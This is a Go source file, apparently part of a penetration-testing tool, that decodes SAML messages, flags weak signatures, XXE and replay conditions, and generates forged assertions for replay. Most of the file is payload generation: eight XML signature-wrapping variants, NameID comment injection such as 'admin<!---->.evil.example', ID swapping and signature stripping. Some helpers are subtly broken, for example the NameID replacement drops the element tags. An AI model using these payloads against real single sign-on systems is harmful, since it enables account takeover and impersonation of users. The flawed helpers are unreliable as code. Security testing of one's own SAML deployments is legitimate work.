// Package saml parses SAMLRequest/SAMLResponse messages (base64 + deflate/gzip)
// and tests signature-wrapping (XSW 1-8), XML comment injection in NameID,
// missing assertion/envelope signatures, replay, XXE and SP/IdP schema
// confusion. Modified assertions are generated for replay through the HTTP tool.
package saml

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"compress/zlib"
	"encoding/base64"
	"fmt"
	"io"
	"regexp"
	"strings"
)

// ATTACK techniques reported with SAML findings.
const (
	ATTACKForgeWebCreds = "T1606.001"
	ATTACKValidAccounts = "T1078"
)

// Finding is one SAML weakness.
type Finding struct {
	Check    string   `json:"check"`
	Severity string   `json:"severity"`
	Summary  string   `json:"summary"`
	Evidence string   `json:"evidence,omitempty"`
	ATTACK   []string `json:"attack"`
}

// XSWVariant is one generated signature-wrapping payload.
type XSWVariant struct {
	Name string `json:"name"`
	XML  []byte `json:"-"`
}

// Decode unwraps a SAML message: base64 (std or raw), then deflate/zlib/gzip or
// plain XML.
func Decode(raw string) ([]byte, error) {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return nil, fmt.Errorf("saml: empty message")
	}
	if i := strings.Index(raw, "="); i > 0 && strings.Contains(raw[:i], "SAML") {
		raw = raw[i+1:]
	}
	b, err := base64.StdEncoding.DecodeString(raw)
	if err != nil {
		b, err = base64.RawStdEncoding.DecodeString(raw)
	}
	if err != nil {
		if strings.HasPrefix(raw, "<") {
			return []byte(raw), nil
		}
		return nil, fmt.Errorf("saml: base64: %w", err)
	}
	if bytes.HasPrefix(b, []byte("<")) {
		return b, nil
	}
	if out, err := inflate(b); err == nil {
		return out, nil
	}
	if out, err := gunzip(b); err == nil {
		return out, nil
	}
	return b, nil
}

func inflate(b []byte) ([]byte, error) {
	if r, err := zlib.NewReader(bytes.NewReader(b)); err == nil {
		defer r.Close()
		return io.ReadAll(io.LimitReader(r, 8<<20))
	}
	r := flate.NewReader(bytes.NewReader(b))
	defer r.Close()
	return io.ReadAll(io.LimitReader(r, 8<<20))
}

func gunzip(b []byte) ([]byte, error) {
	r, err := gzip.NewReader(bytes.NewReader(b))
	if err != nil {
		return nil, err
	}
	defer r.Close()
	return io.ReadAll(io.LimitReader(r, 8<<20))
}

// Checks inspects a decoded SAML document for structural weaknesses.
func Checks(doc []byte) []Finding {
	s := string(doc)
	attack := []string{ATTACKForgeWebCreds, ATTACKValidAccounts}
	var out []Finding
	if strings.Contains(s, "<!DOCTYPE") && strings.Contains(strings.ToUpper(s), "<!ENTITY") {
		out = append(out, Finding{Check: "xxe", Severity: "high", Summary: "Document declares an external entity; test XXE.", ATTACK: attack})
	}
	if strings.Contains(s, "<ds:Signature") || strings.Contains(s, "<Signature") {
		if !hasAssertionSignature(s) {
			out = append(out, Finding{Check: "signature_envelope_only", Severity: "high", Summary: "Signature is on the Response, not the Assertion.", ATTACK: attack})
		}
	} else {
		out = append(out, Finding{Check: "unsigned", Severity: "critical", Summary: "No XML signature found.", ATTACK: attack})
	}
	if !regexp.MustCompile(`(?i)\bID\s*=`).MatchString(s) {
		out = append(out, Finding{Check: "missing_id", Severity: "medium", Summary: "No unique ID; assertion replay may be possible.", ATTACK: attack})
	}
	if !regexp.MustCompile(`(?i)NotOnOrAfter`).MatchString(s) {
		out = append(out, Finding{Check: "missing_expiry", Severity: "medium", Summary: "No NotOnOrAfter condition; replay may be possible.", ATTACK: attack})
	}
	return out
}

func hasAssertionSignature(s string) bool {
	a := strings.Index(s, "Assertion")
	sig := strings.Index(s, "Signature")
	return a >= 0 && sig > a
}

// CommentInjection inserts an XML comment into a NameID value.
func CommentInjection(nameID, payload string) string {
	if payload == "" {
		payload = ".evil.example"
	}
	return fmt.Sprintf(`<saml:NameID>%s<!---->%s</saml:NameID>`, nameID, payload)
}

// XSWVariants generates eight signature-wrapping variants of doc.
func XSWVariants(doc []byte) ([]XSWVariant, error) {
	s := string(doc)
	assertion, ok := extractElement(s, "Assertion")
	if !ok {
		return nil, fmt.Errorf("saml: no Assertion element")
	}
	sig, hasSig := extractElement(s, "Signature")
	_ = hasSig
	out := []XSWVariant{
		{Name: "xsw1_copy_assertion_before", XML: []byte(strings.Replace(s, assertion, assertion+assertion, 1))},
		{Name: "xsw2_sig_on_copy", XML: []byte(strings.Replace(s, assertion, assertion+moveSignature(assertion, sig), 1))},
		{Name: "xsw3_wrap_extension", XML: []byte(strings.Replace(s, assertion, "<Extensions>"+assertion+"</Extensions>", 1))},
		{Name: "xsw4_id_swap", XML: []byte(strings.Replace(s, assertion, swapAssertionID(assertion), 1))},
		{Name: "xsw5_duplicate_response", XML: []byte(s + s)},
		{Name: "xsw6_comment_nameid", XML: []byte(replaceNameID(s, "admin<!---->.evil.example"))},
		{Name: "xsw7_strip_assertion_sig", XML: []byte(strings.Replace(s, sig, "", 1))},
		{Name: "xsw8_sig_after_copy", XML: []byte(strings.Replace(s, assertion, assertion+sig+assertion, 1))},
	}
	seen := map[string]bool{}
	for _, v := range out {
		if len(v.XML) == 0 {
			return nil, fmt.Errorf("saml: empty XSW variant %s", v.Name)
		}
		if seen[v.Name] {
			return nil, fmt.Errorf("saml: duplicate XSW variant %s", v.Name)
		}
		seen[v.Name] = true
	}
	return out, nil
}

func extractElement(s, local string) (string, bool) {
	// Match <prefix:local ...> ... </prefix:local> or <local ...>...</local>.
	re := regexp.MustCompile(`(?s)<([a-zA-Z0-9]+:)?` + local + `\b.*?</([a-zA-Z0-9]+:)?` + local + `>`)
	m := re.FindString(s)
	return m, m != ""
}

func moveSignature(assertion, sig string) string {
	if sig == "" {
		return assertion
	}
	return strings.Replace(assertion, "</", sig+"</", 1)
}

func swapAssertionID(assertion string) string {
	re := regexp.MustCompile(`(?i)\bID\s*=\s*"[^"]*"`)
	return re.ReplaceAllString(assertion, `ID="xsw-forged"`)
}

func replaceNameID(s, value string) string {
	re := regexp.MustCompile(`(?s)<([a-zA-Z0-9]+:)?NameID\b[^>]*>.*?</([a-zA-Z0-9]+:)?NameID>`)
	return re.ReplaceAllString(s, value)
}
